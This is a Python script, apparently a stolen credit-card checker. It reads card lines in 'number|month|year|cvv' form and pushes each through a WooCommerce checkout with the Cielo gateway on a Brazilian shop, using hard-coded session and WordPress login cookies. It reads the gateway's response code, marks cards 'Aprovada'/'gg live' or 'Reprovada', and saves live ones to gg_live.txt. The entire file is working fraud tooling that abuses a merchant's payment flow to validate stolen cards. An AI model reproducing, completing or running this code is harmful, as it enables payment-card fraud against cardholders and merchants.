import requests,json
from bs4 import BeautifulSoup
import re
import random,string
from colorama import init, Fore
import time
from urllib.parse import urlparse, parse_qs
while True:
    init()
    card_type = input("lista:")
    dados_cartao = card_type.split("|")
    cartao = dados_cartao[0]
    mes = dados_cartao[1]
    ano = dados_cartao[2]
    cvv = dados_cartao[3]
    bloco1 = cartao[0:4]
    bloco2 = cartao[4:8]
    bloco3 = cartao[8:12]
    bloco4 = cartao[12:]
    bin = cartao[0:6]
    headers = {
    'authority': '',
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language': 'pt-BR,pt;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6',
    'cache-control': 'max-age=0',
    'content-type': 'multipart/form-data; boundary=----WebKitFormBoundary7wq6rbmNJvb3VlwN',
    'cookie': '_fbp=fb.2.1688171611552.1857630329; cerber_groove=beaf2a1ec6825cdb91112ec9357b9e60; cerber_groove_x_hiOwjmUIz0t17ra9lBufsE8egW6pq=BNMDlJhAG0UfYX6sbOF1iaroPq; tk_ai=on4m%2BuSAQ4dJJZ7Xg%2B9t0wZv; energyplus-session=a40a2bf1cb0cb79ac2b55bff24fe542b; wordpress_test_cookie=WP%20Cookie%20check; _gid=GA1.3.1730099551.1688432779; _ga=GA1.1.72786669.1688171605; _lscache_vary=8b519ff8da7fed4936eb04efceaad0fb; wordpress_logged_in_bb37a25c7663cf6840d6a695b17c3e69=vfnfnndn%7C1689642493%7CP2ihM3jdck26Hq8WKhWZ1ZMCEK8zdHHe7Lp7hu8hFPD%7Cd35389b0e530918930c813fde57977bcba92079577e1517a680ebfa6c6deecb9; _ga_6205G5TESK=GS1.1.1688432778.2.1.1688432819.19.0.0; _ga_BQ7GSYGMYM=GS1.1.1688432779.2.1.1688432819.0.0.0; _ga_BDLGKJ11W3=GS1.1.1688432779.2.1.1688432819.0.0.0; tk_or=%22%22; tk_r3d=%22%22; tk_lr=%22%22; tk_qs=',
    'origin': '',
    'referer': '',
    'sec-ch-ua': '"Not.A/Brand";v="8", "Chromium";v="114", "Microsoft Edge";v="114"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'sec-fetch-user': '?1',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Edg/114.0.1823.67',
}

    data = '------WebKitFormBoundary7wq6rbmNJvb3VlwN\r\nContent-Disposition: form-data; name="quantity"\r\n\r\n1\r\n------WebKitFormBoundary7wq6rbmNJvb3VlwN\r\nContent-Disposition: form-data; name="add-to-cart"\r\n\r\n1861\r\n------WebKitFormBoundary7wq6rbmNJvb3VlwN\r\nContent-Disposition: form-data; name="wscp-postcode"\r\n\r\n\r\n------WebKitFormBoundary7wq6rbmNJvb3VlwN\r\nContent-Disposition: form-data; name="wscp-nonce"\r\n\r\n48a692e73e\r\n------WebKitFormBoundary7wq6rbmNJvb3VlwN--\r\n'

    response = requests.post(
        '',
        headers=headers,
        data=data,
    )


    headers = {
    'authority': 'site',
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language': 'pt-BR,pt;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6',
    'cache-control': 'max-age=0',
    'cookie': '_fbp=fb.2.1688171611552.1857630329; cerber_groove=beaf2a1ec6825cdb91112ec9357b9e60; cerber_groove_x_hiOwjmUIz0t17ra9lBufsE8egW6pq=BNMDlJhAG0UfYX6sbOF1iaroPq; tk_ai=on4m%2BuSAQ4dJJZ7Xg%2B9t0wZv; energyplus-session=a40a2bf1cb0cb79ac2b55bff24fe542b; wordpress_test_cookie=WP%20Cookie%20check; _gid=GA1.3.1730099551.1688432779; _ga=GA1.1.72786669.1688171605; _lscache_vary=8b519ff8da7fed4936eb04efceaad0fb; wordpress_logged_in_bb37a25c7663cf6840d6a695b17c3e69=vfnfnndn%7C1689642493%7CP2ihM3jdck26Hq8WKhWZ1ZMCEK8zdHHe7Lp7hu8hFPD%7Cd35389b0e530918930c813fde57977bcba92079577e1517a680ebfa6c6deecb9; _ga_6205G5TESK=GS1.1.1688432778.2.1.1688432819.19.0.0; _ga_BQ7GSYGMYM=GS1.1.1688432779.2.1.1688432819.0.0.0; _ga_BDLGKJ11W3=GS1.1.1688432779.2.1.1688432819.0.0.0; tk_or=%22%22; tk_r3d=%22%22; tk_lr=%22%22; tk_qs=; woocommerce_items_in_cart=1; wp_woocommerce_session_bb37a25c7663cf6840d6a695b17c3e69=281%7C%7C1688605809%7C%7C1688602209%7C%7Cfbd7b4f854c7278a2d2d52ab73a3e0cf; woocommerce_cart_hash=eb5f8b8d17ef0bc906c50c10f5c46ebd',
    'referer': '',
    'sec-ch-ua': '"Not.A/Brand";v="8", "Chromium";v="114", "Microsoft Edge";v="114"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'sec-fetch-user': '?1',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Edg/114.0.1823.67',
}

    response = requests.get('',headers=headers)

    headers = {
    'authority': '',
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language': 'pt-BR,pt;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6',
    'cookie': '_fbp=fb.2.1688171611552.1857630329; cerber_groove=beaf2a1ec6825cdb91112ec9357b9e60; cerber_groove_x_hiOwjmUIz0t17ra9lBufsE8egW6pq=BNMDlJhAG0UfYX6sbOF1iaroPq; tk_ai=on4m%2BuSAQ4dJJZ7Xg%2B9t0wZv; wordpress_test_cookie=WP%20Cookie%20check; _gid=GA1.3.1730099551.1688432779; _ga=GA1.1.72786669.1688171605; _lscache_vary=8b519ff8da7fed4936eb04efceaad0fb; wordpress_logged_in_bb37a25c7663cf6840d6a695b17c3e69=vfnfnndn%7C1689642493%7CP2ihM3jdck26Hq8WKhWZ1ZMCEK8zdHHe7Lp7hu8hFPD%7Cd35389b0e530918930c813fde57977bcba92079577e1517a680ebfa6c6deecb9; _ga_6205G5TESK=GS1.1.1688432778.2.1.1688432819.19.0.0; _ga_BQ7GSYGMYM=GS1.1.1688432779.2.1.1688432819.0.0.0; _ga_BDLGKJ11W3=GS1.1.1688432779.2.1.1688432819.0.0.0; tk_or=%22%22; tk_r3d=%22%22; tk_lr=%22%22; wp_woocommerce_session_bb37a25c7663cf6840d6a695b17c3e69=281%7C%7C1688605809%7C%7C1688602209%7C%7Cfbd7b4f854c7278a2d2d52ab73a3e0cf; energyplus-session=680c0c07e48c941207651dff4c63597d; tk_qs=; woocommerce_items_in_cart=1; woocommerce_cart_hash=eb5f8b8d17ef0bc906c50c10f5c46ebd',
    'referer': '',
    'sec-ch-ua': '"Not.A/Brand";v="8", "Chromium";v="114", "Microsoft Edge";v="114"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'sec-fetch-user': '?1',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Edg/114.0.1823.67',
}

    response = requests.get('', headers=headers)
    soup = BeautifulSoup(response.content, 'html.parser')
    nonce_tag = soup.find('input', {'name': 'woocommerce-process-checkout-nonce'}) #cielo_webservice[hash]
    if nonce_tag:
        nonce = nonce_tag.get('value')


        headers = {
    'authority': '',
    'accept': '*/*',
    'accept-language': 'pt-BR,pt;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'cookie': '_fbp=fb.2.1688171611552.1857630329; cerber_groove=beaf2a1ec6825cdb91112ec9357b9e60; cerber_groove_x_hiOwjmUIz0t17ra9lBufsE8egW6pq=BNMDlJhAG0UfYX6sbOF1iaroPq; tk_ai=on4m%2BuSAQ4dJJZ7Xg%2B9t0wZv; wordpress_test_cookie=WP%20Cookie%20check; _gid=GA1.3.1730099551.1688432779; _ga=GA1.1.72786669.1688171605; _lscache_vary=8b519ff8da7fed4936eb04efceaad0fb; wordpress_logged_in_bb37a25c7663cf6840d6a695b17c3e69=vfnfnndn%7C1689642493%7CP2ihM3jdck26Hq8WKhWZ1ZMCEK8zdHHe7Lp7hu8hFPD%7Cd35389b0e530918930c813fde57977bcba92079577e1517a680ebfa6c6deecb9; _ga_6205G5TESK=GS1.1.1688432778.2.1.1688432819.19.0.0; _ga_BQ7GSYGMYM=GS1.1.1688432779.2.1.1688432819.0.0.0; _ga_BDLGKJ11W3=GS1.1.1688432779.2.1.1688432819.0.0.0; tk_or=%22%22; tk_r3d=%22%22; tk_lr=%22%22; wp_woocommerce_session_bb37a25c7663cf6840d6a695b17c3e69=281%7C%7C1688605809%7C%7C1688602209%7C%7Cfbd7b4f854c7278a2d2d52ab73a3e0cf; energyplus-session=680c0c07e48c941207651dff4c63597d; woocommerce_items_in_cart=1; woocommerce_cart_hash=eb5f8b8d17ef0bc906c50c10f5c46ebd; tk_qs=',
    'origin': '',
    'referer': '',
    'sec-ch-ua': '"Not.A/Brand";v="8", "Chromium";v="114", "Microsoft Edge";v="114"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Edg/114.0.1823.67',
    'x-requested-with': 'XMLHttpRequest',
}

        params = {
    'wc-ajax': 'update_order_review',
    'wfacp_id': '364',
    'wfacp_is_checkout_override': 'yes',
}

        data = ''

        response = requests.post('', params=params,headers=headers, data=data)


        headers = {
    'authority': '',
    'accept': 'application/json, text/javascript, */*; q=0.01',
    'accept-language': 'pt-BR,pt;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'cookie': '_fbp=fb.2.1688171611552.1857630329; cerber_groove=beaf2a1ec6825cdb91112ec9357b9e60; cerber_groove_x_hiOwjmUIz0t17ra9lBufsE8egW6pq=BNMDlJhAG0UfYX6sbOF1iaroPq; tk_ai=on4m%2BuSAQ4dJJZ7Xg%2B9t0wZv; energyplus-session=a40a2bf1cb0cb79ac2b55bff24fe542b; wordpress_test_cookie=WP%20Cookie%20check; _gid=GA1.3.1730099551.1688432779; _ga=GA1.1.72786669.1688171605; _lscache_vary=8b519ff8da7fed4936eb04efceaad0fb; wordpress_logged_in_bb37a25c7663cf6840d6a695b17c3e69=vfnfnndn%7C1689642493%7CP2ihM3jdck26Hq8WKhWZ1ZMCEK8zdHHe7Lp7hu8hFPD%7Cd35389b0e530918930c813fde57977bcba92079577e1517a680ebfa6c6deecb9; _ga_6205G5TESK=GS1.1.1688432778.2.1.1688432819.19.0.0; _ga_BQ7GSYGMYM=GS1.1.1688432779.2.1.1688432819.0.0.0; _ga_BDLGKJ11W3=GS1.1.1688432779.2.1.1688432819.0.0.0; tk_or=%22%22; tk_r3d=%22%22; tk_lr=%22%22; woocommerce_items_in_cart=1; wp_woocommerce_session_bb37a25c7663cf6840d6a695b17c3e69=281%7C%7C1688605809%7C%7C1688602209%7C%7Cfbd7b4f854c7278a2d2d52ab73a3e0cf; tk_qs=; woocommerce_cart_hash=76e7f20e58007d34649b1e7588bcd842',
    'origin': '',
    'referer': '',
    'sec-ch-ua': '"Not.A/Brand";v="8", "Chromium";v="114", "Microsoft Edge";v="114"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Edg/114.0.1823.67',
    'x-requested-with': 'XMLHttpRequest',
}

        params = {
            'wc-ajax': 'checkout',
            'wfacp_id': '364',
            'wfacp_is_checkout_override': 'yes',
        }

        data = ''

        response = requests.post('', params=params,headers=headers, data=data)
        api = response.json()
        result = api['result']
        if 'failure' in result:
            print(Fore.YELLOW + f'#Erro -> {card_type} -> [NÂO TESTADO]')
            headers = {
    'authority': '',
    'accept': 'text/html, */*; q=0.01',
    'accept-language': 'pt-BR,pt;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6',
    'cookie': '',           
    'referer': '',
    'sec-ch-ua': '"Not.A/Brand";v="8", "Chromium";v="114", "Microsoft Edge";v="114"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-origin',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Edg/114.0.1823.67',
    'x-requested-with': 'XMLHttpRequest',
}

            params = {
            'remove_item': 'f9d1152547c0bde01830b7e8bd60024c',
            '_wpnonce': '0586f02b25',
        }

            response = requests.get('', params=params,headers=headers)
            headers = {
        'authority': '',
        'accept': 'text/html, */*; q=0.01',
        'accept-language': 'pt-BR,pt;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6',
        'cookie': '_fbp=fb.2.1688171611552.1857630329; cerber_groove=beaf2a1ec6825cdb91112ec9357b9e60; cerber_groove_x_hiOwjmUIz0t17ra9lBufsE8egW6pq=BNMDlJhAG0UfYX6sbOF1iaroPq; tk_ai=on4m%2BuSAQ4dJJZ7Xg%2B9t0wZv; wordpress_test_cookie=WP%20Cookie%20check; _gid=GA1.3.1730099551.1688432779; _ga=GA1.1.72786669.1688171605; _lscache_vary=8b519ff8da7fed4936eb04efceaad0fb; wordpress_logged_in_bb37a25c7663cf6840d6a695b17c3e69=vfnfnndn%7C1689642493%7CP2ihM3jdck26Hq8WKhWZ1ZMCEK8zdHHe7Lp7hu8hFPD%7Cd35389b0e530918930c813fde57977bcba92079577e1517a680ebfa6c6deecb9; _ga_6205G5TESK=GS1.1.1688432778.2.1.1688432819.19.0.0; _ga_BQ7GSYGMYM=GS1.1.1688432779.2.1.1688432819.0.0.0; _ga_BDLGKJ11W3=GS1.1.1688432779.2.1.1688432819.0.0.0; tk_or=%22%22; tk_r3d=%22%22; tk_lr=%22%22; wp_woocommerce_session_bb37a25c7663cf6840d6a695b17c3e69=281%7C%7C1688605809%7C%7C1688602209%7C%7Cfbd7b4f854c7278a2d2d52ab73a3e0cf; energyplus-session=bd17e7f719f4992cc5a70e6d075dd464; tk_qs=',
        'referer': '',
        'sec-ch-ua': '"Not.A/Brand";v="8", "Chromium";v="114", "Microsoft Edge";v="114"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Edg/114.0.1823.67',
        'x-requested-with': 'XMLHttpRequest',
    }

            params = {
                'removed_item': '1',
            }

            response = requests.get('', params=params, headers=headers)
        else:
            pay = response.text
            link = pay.split('redirect":"')[1].split('"')[0]
            link = link.replace("\\/", "/")


            def px(content, start_str, end_str, index):
                return content.split(start_str, index)[-1].split(end_str, index)[0]

            headers = {
        'authority': '',
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'accept-language': 'pt-BR,pt;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6',
        'cookie': '_fbp=fb.2.1688171611552.1857630329; cerber_groove=beaf2a1ec6825cdb91112ec9357b9e60; cerber_groove_x_hiOwjmUIz0t17ra9lBufsE8egW6pq=BNMDlJhAG0UfYX6sbOF1iaroPq; tk_ai=on4m%2BuSAQ4dJJZ7Xg%2B9t0wZv; energyplus-session=a40a2bf1cb0cb79ac2b55bff24fe542b; wordpress_test_cookie=WP%20Cookie%20check; _gid=GA1.3.1730099551.1688432779; _ga=GA1.1.72786669.1688171605; _lscache_vary=8b519ff8da7fed4936eb04efceaad0fb; wordpress_logged_in_bb37a25c7663cf6840d6a695b17c3e69=vfnfnndn%7C1689642493%7CP2ihM3jdck26Hq8WKhWZ1ZMCEK8zdHHe7Lp7hu8hFPD%7Cd35389b0e530918930c813fde57977bcba92079577e1517a680ebfa6c6deecb9; _ga_6205G5TESK=GS1.1.1688432778.2.1.1688432819.19.0.0; _ga_BQ7GSYGMYM=GS1.1.1688432779.2.1.1688432819.0.0.0; _ga_BDLGKJ11W3=GS1.1.1688432779.2.1.1688432819.0.0.0; tk_or=%22%22; tk_r3d=%22%22; tk_lr=%22%22; wp_woocommerce_session_bb37a25c7663cf6840d6a695b17c3e69=281%7C%7C1688605809%7C%7C1688602209%7C%7Cfbd7b4f854c7278a2d2d52ab73a3e0cf; tk_qs=',
        'referer': '',
        'sec-ch-ua': '"Not.A/Brand";v="8", "Chromium";v="114", "Microsoft Edge";v="114"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'document',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-user': '?1',
        'upgrade-insecure-requests': '1',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Edg/114.0.1823.67',
    }

            response = requests.get(link,headers=headers)
            s = requests.Session()
            response = s.get(link, headers=headers)
            final = response.content.decode('utf-8')
            retorno = px(final, 'LR:</b> ',' &#8211', 1)
            if '00' in retorno:
                print(Fore.GREEN + f'#Aprovada -> {card_type} -> [R$21,87] -> gg live -> @7nwr')
                live = f'#Aprovada -> {card_type} -> [R$21,87] -> gg live -> @7nwr'
                with open('gg_live.txt', 'a', encoding='utf-8') as f:
                    f.write(str(live) + '\n')
            else:
                print(Fore.RED + f'#Reprovada -> {card_type} -> [R$21,87] -> gg die -> @7nwr')
                
                
            
    else:
        print(Fore.YELLOW + f'#Erro na api')
